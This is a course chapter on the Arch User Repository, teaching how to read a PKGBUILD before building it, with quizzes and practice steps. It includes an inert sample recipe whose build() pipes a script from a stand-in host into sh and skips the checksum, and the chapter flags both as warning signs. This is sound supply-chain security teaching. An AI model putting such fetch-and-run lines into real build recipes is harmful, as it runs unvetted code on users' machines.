# The AUR and trust: reading a recipe before you run it

> Objectives: say what the AUR is and what it is not, read a PKGBUILD field by field, follow the four steps from build files to an installed package, spot the lines in a recipe that deserve suspicion, and explain why an AUR package is your responsibility to update.
>
> Snapshot: written against the ArchWiki Arch User Repository page (last edited 17 December 2026) and the manual pages of PKGBUILD(5) and makepkg(8) as read on the dates listed in the resources. The live pages always win. The incident described below is reported as it was known on 12 June 2026, from press coverage; the course does not update it.

Chapter 7 gave you one source of software, the official repositories, where binary packages are built and signed by the distribution. This chapter is about the other source, the one Arch is famous for, and about the habit that makes it safe to use: reading before running.

## What the AUR is, and what it is not

The **Arch User Repository (AUR)** is, in the wiki's words, a community-driven repository. It does not hold programs. It holds **package descriptions**, called PKGBUILDs, that let you compile a package from source with `makepkg` and then install it with `pacman`. The FAQ puts it plainly: the packages on the AUR are merely "build scripts", recipes to build binaries for pacman.

That has three consequences you should hold on to:

| | Official repositories | AUR |
| --- | --- | --- |
| What you download | a ready-built binary package | a recipe, then the source it names |
| Who made it | distribution maintainers | any user |
| How it is installed | `pacman -S` | build with `makepkg`, then `pacman -U` |
| Who updates it | `pacman -Syu` | **you** |

The wiki's warning leaves no room: AUR packages are user-produced content, the PKGBUILDs are completely unofficial and have not been thoroughly vetted, and any use is at your own risk. The AUR still matters for Arch. It exists to share new packages from the community and to speed up the arrival of popular ones in the `extra` repository: the page says a good number of the official packages started in the AUR, the community can **vote**, and the FAQ says usually at least 10 votes are required, plus a Package Maintainer willing to look after the package.

## What went wrong in June 2026

The warning is not abstract. On 12 June 2026 Phoronix reported that more than 400 user-supplied AUR packages had been compromised; by that evening, its count had grown to 1,579 packages in a linked list that it called many but not all of the affected ones. It reported that Arch developers had deleted all the malicious commits they were aware of, and that only the AUR was affected, not the official packages. The articles read for this chapter do not say how the attackers got in, so this chapter does not say either, and the ArchWiki AUR page links to an Arch news item about an AUR malicious-packages incident, which was not read for this chapter.

The lesson does not depend on the cause: **the same system that lets anyone share a recipe lets anyone share a bad one**, and the tooling will run what it is given. Which brings us to the one skill this chapter teaches.

## Anatomy of a recipe

A PKGBUILD is a **Bash script** that `makepkg` reads. The `PKGBUILD(5)` manual describes the fields, and you can read most recipes with this short list:

- `pkgname`, `pkgver`, `pkgrel`: the package name, the upstream version, and the distribution's own release number.
- `pkgdesc`, `url`, `license`: description, project website, licences.
- `arch`: the architectures supported (`any` for packages without architecture-specific files).
- `depends` and `makedepends`: what is needed to run the program, and what is needed only to build it.
- `source`: the files needed to build, local to the recipe or downloaded from a URL.
- `sha256sums`: checksums for each source; the manual says that `SKIP` in place of a hash means the integrity check is skipped for that source.
- `validpgpkeys`: PGP fingerprints; if present, only signatures from those keys are accepted.
- Functions: `build()` compiles or adjusts the sources and runs in `$srcdir`; `package()` is required, installs the files into `$pkgdir` (the future root of the package) and runs under `fakeroot`; `prepare()`, `check()` and `pkgver()` are optional.

Here is a harmless recipe for an imaginary program. Read it as you would read one from the AUR:

```bash
pkgname=hello-demo
pkgver=1.0.0
pkgrel=1
pkgdesc="A tiny demo program that prints a greeting"
arch=('x86_64')
url="https://example.invalid/hello-demo"
license=('MIT')
depends=('glibc')
makedepends=('gcc' 'make')
source=("$pkgname-$pkgver.tar.gz::https://example.invalid/releases/$pkgname-$pkgver.tar.gz")
sha256sums=('0000000000000000000000000000000000000000000000000000000000000000')

build() {
  cd "$srcdir/$pkgname-$pkgver"
  make
}

package() {
  cd "$srcdir/$pkgname-$pkgver"
  make DESTDIR="$pkgdir" PREFIX=/usr install
}
```

The checksum is a placeholder and the domain does not exist; the point is the shape. A source from the project's own site, a checksum, a `build()` that compiles, and a `package()` that installs into `$pkgdir` and nowhere else.

Now a second recipe, built to be **inert** but to show what should stop you:

```bash
pkgname=hello-demo-bin
pkgver=1.0.0
pkgrel=1
pkgdesc="A tiny demo program"
arch=('x86_64')
url="https://example.invalid/hello-demo"
license=('MIT')
source=("https://example.invalid/releases/hello-demo-$pkgver.tar.gz")
sha256sums=('SKIP')

build() {
  curl -fsSL https://downloads.example.invalid/setup.sh | sh
}

package() {
  install -Dm755 "$srcdir/hello-demo" "$pkgdir/usr/bin/hello-demo"
}
```

Two lines should make you stop. `build()` downloads a script from **a different host than the one in `source`** and runs it at once, so what executes on your machine is code nobody listed or checked. And a release tarball with `SKIP` instead of a checksum means nothing is verified about what you downloaded. The AUR page says that version-control packages (the `-git` ones) cannot checksum a VCS source, so `SKIP` there is expected; for a fixed release archive it is a reason to ask why. These are the judgement calls of an experienced reader, not rules from the wiki; the wiki only says to read everything and to ask when in doubt.

## The four steps

The wiki gives the whole procedure in four lines, and the second is flagged as the most important:

1. **Acquire the build files.** The preferred method is to clone the package's git repository (the "Git Clone URL" on its AUR page), because later updates are a `git pull` away. Snapshots and the read-only GitHub mirror also exist. Before you clone, read the package's page: the description, the date of the last update, the comments.
2. **Verify the PKGBUILD.** The wiki's warning: carefully check the PKGBUILD, any `.install` files and any other files in the repository for malicious or dangerous commands, and if in doubt, do not build; ask on the forums or the mailing list, because malicious code has been found in packages before. Read with a pager such as `less`. If the sources come with a `.sig` or `.asc` signature, acquire a key from `validpgpkeys`, but **malicious code may be signed too**, so a good signature never replaces reading. Tools that scan recipes exist; the wiki says they are not substitutes for careful manual verification.
3. **Build the package.** Run `makepkg` as a **normal user**; the manual lists "User attempted to run makepkg as root" as an error. Useful flags from the wiki and the manual: `-s` installs missing dependencies with pacman (AUR dependencies you must build first yourself), `-r` removes build-only dependencies afterwards, `-c` cleans the working files, `--packagelist` lists the package files that would be produced without building, and `-i` installs the result after a successful build. First make sure the `base-devel` group is installed, because the AUR assumes it is.
4. **Install the package.** With `pacman -U package_file`, the `-U` operation from chapter 7.

A detail that explains why step 2 comes before step 3: the build runs **as you**, with your files within reach. Packages can also ship `.install` scripts, and pacman runs those during installation, which pacman does with root's privileges, so the same care applies to them. The second sentence is an inference from how installation works, not a quote.

## Updates are your job

Because the AUR is unsupported, the wiki says, any package you install from it is your responsibility to update, not pacman's. Two things follow:

- **Rebuilds.** When a library in the official repositories is updated, AUR packages that depend on it may need to be rebuilt. The `checkrebuild` tool and the `rebuild-detector` hook help find them.
- **Re-reading.** To update, you `git pull` in the package directory, then follow the same steps. Look at what changed since the last commit with `git show` before you build: the wiki suggests it as a tip, and it is the cheapest security check there is.

To see what you have installed from outside the repositories, `pacman -Qm` lists installed packages that are not found in a sync database. The wiki also uses it to find which of them have **disappeared from the AUR**.

**AUR helpers** are tools that automate these steps. The wiki says they are unsupported by definition, and this course does not use one, so that you do each step once by hand and know what a helper is doing for you, and what it cannot do for you: it can fetch and build faster, but it cannot judge a recipe.

## Practice: one package, four steps, one note

In the VM, as your ordinary user, with the live AUR page open at *Installing and upgrading packages*:

```text
1. Prepare:  base-devel installed?   build directory chosen
2. Choose:   one small package with a clear purpose (write why you want it)
3. Acquire:  git clone; open its AUR page, note the last update and read the comments
4. Verify:   read every file; write a note (see below)
5. Build:    makepkg -s, without installing; check the file produced
6. Install:  pacman -U that file; then pacman -Qm and pacman -Qo on one of its files
```

The note in step 4 is the exercise. Write four lines: **where** the sources come from (list every host), **how** they are checked (checksum, signature or neither), **what** `build()` and `package()` do beyond compiling and copying files, and **whether** an `.install` file exists and what it runs. If you cannot fill in a line, you have not finished reading.

Then try the two recipes in this chapter on paper: which of the four lines can you fill in for the first, and which can you not fill in for the second?

Common mistakes: running `makepkg` as root; skipping step 2 because the package is popular (votes measure popularity, not safety); installing with `-i` the first time, before reading what was built; and never updating what you installed from the AUR.

## In the field: reading code you did not write

Everything above is **static review**: reading code to decide whether to run it. It is the same skill used to audit a dependency, to triage a suspicious script, or to review a contribution, and it is the front line of **supply chain security**. The AUR makes the stakes concrete because a build is code execution on your machine.

On your own machine, read-only: run `pacman -Qm` and add to `machine-card.txt` the number of packages that come from outside the official repositories and, for each, where its recipe came from. Do not open, build or run recipes from sources you do not control on a machine you care about.

The detour below is the classic argument about why this problem never fully goes away.

## Key takeaways: the AUR and trust

- The AUR holds recipes (PKGBUILDs), not binaries; users, not the distribution, wrote them, and they are not vetted.
- A PKGBUILD is a Bash script: read `source`, the checksums, `build()` and `package()`, and any `.install` file.
- The four steps are acquire, verify, build with `makepkg` as a normal user, and install with `pacman -U`; verification is the one that matters.
- A good signature proves who signed, not that the code is safe.
- You update AUR packages yourself: `git pull`, look at the changes, rebuild; and rebuild when a library they depend on changes.
- `pacman -Qm` lists what did not come from a repository.
- Helpers automate the steps but cannot judge a recipe, and the wiki calls them unsupported.

```quiz
What does the AUR actually store?
- [ ] Compiled binary packages ready for pacman -S
- [x] Build recipes (PKGBUILDs) that you compile yourself with makepkg
- [ ] Only packages vetted by Arch developers
> The wiki describes the AUR as a repository of package descriptions, and the FAQ calls them merely build scripts. They are user-produced and not thoroughly vetted.
```

```quiz
Which step does the wiki call the most important one when installing from the AUR?
- [ ] Voting for the package
- [x] Verifying the PKGBUILD and accompanying files
- [ ] Adjusting makepkg.conf for speed
> The wiki's list marks verification as the most important step, to check that the PKGBUILD and accompanying files are not malicious or untrustworthy.
```

```quiz
A recipe's source is a release tarball from the project, but its sha256sums entry is SKIP. What is the right reaction?
- [ ] Nothing: SKIP is always fine
- [x] Ask why: SKIP disables the integrity check for that source, and it is expected mainly for version-control sources
- [ ] Add --skipinteg to be consistent
> The PKGBUILD manual says SKIP skips the integrity check for that source, and the AUR page says VCS sources cannot be checksummed. For a fixed archive, SKIP is a question to answer before building.
```

```quiz
The recipe's source is signed and the signature verifies. Does that mean you can skip reading the recipe?
- [ ] Yes, the signature proves the code is safe
- [x] No: the wiki says malicious code may be signed too, so you still must vet the PKGBUILD
- [ ] Yes, but only for version-control packages
> A signature shows who signed, not whether the code is harmless. The wiki asks you to vet the PKGBUILD particularly where it pulls code from outside the repositories.
```

```flashcard
What are the four steps for installing a package from the AUR?
---
Acquire the build files, verify the PKGBUILD and the other files, build the package with makepkg as a normal user, and install it with pacman -U.
```

```flashcard
Why is an AUR package your responsibility to update?
---
The AUR is unsupported, so pacman -Syu does not update it. You pull the new recipe, read what changed, rebuild, and rebuild again when a library it depends on changes.
```

```explain
In your own words: why is reading the PKGBUILD the step that matters most, and what can a signature or a high vote count not tell you?
---
A build runs code as me on my machine, and a recipe is a script that can fetch and run anything. Reading it is the only step that checks what will actually execute. A signature only shows who signed the sources and malicious code can be signed, and votes measure how many people use a package, not whether anyone read it.
```

```resources
- title: Arch User Repository, ArchWiki
  url: https://wiki.archlinux.org/title/Arch_User_Repository
  source: archwiki
  kind: reference
  why: The four steps, the warnings, the update and rebuild advice, the FAQ and the history of the AUR. It changes often; it wins over this chapter.
  checked: 2026-12-17
- title: PKGBUILD(5), PKGBUILD file format
  url: https://man.archlinux.org/man/PKGBUILD.5
  source: manpage
  kind: reference
  why: Every field and function of a recipe, including what SKIP and validpgpkeys mean and what $srcdir and $pkgdir are for.
  checked: 2026-12-17
- title: makepkg(8), package build utility
  url: https://man.archlinux.org/man/makepkg.8
  source: manpage
  kind: reference
  why: What makepkg does and its options, including -s, -i, -c, -r, --verifysource, --packagelist and --printsrcinfo.
  checked: 2026-12-12
- title: Arch Linux Now Believes Malware Incident Under Control, Phoronix
  url: https://www.phoronix.com/news/Arch-Linux-AUR-More-Than-1500
  source: other
  kind: reference
  why: Press coverage of the June 2026 AUR malware incident as it was known on 12 June: the count of affected packages, and the statement that official packages were not affected.
  checked: 2026-12-17
- title: Reflections on Trusting Trust, Ken Thompson
  url: https://courses.csail.mit.edu/6.857/2013/files/Thompson.pdf
  source: other
  kind: detour
  why: Thompson's 1984 Turing Award lecture, three pages long. Its moral is that you cannot trust code you did not totally create yourself, and it shows why reading the recipe is necessary but never sufficient.
  checked: 2026-12-09
```
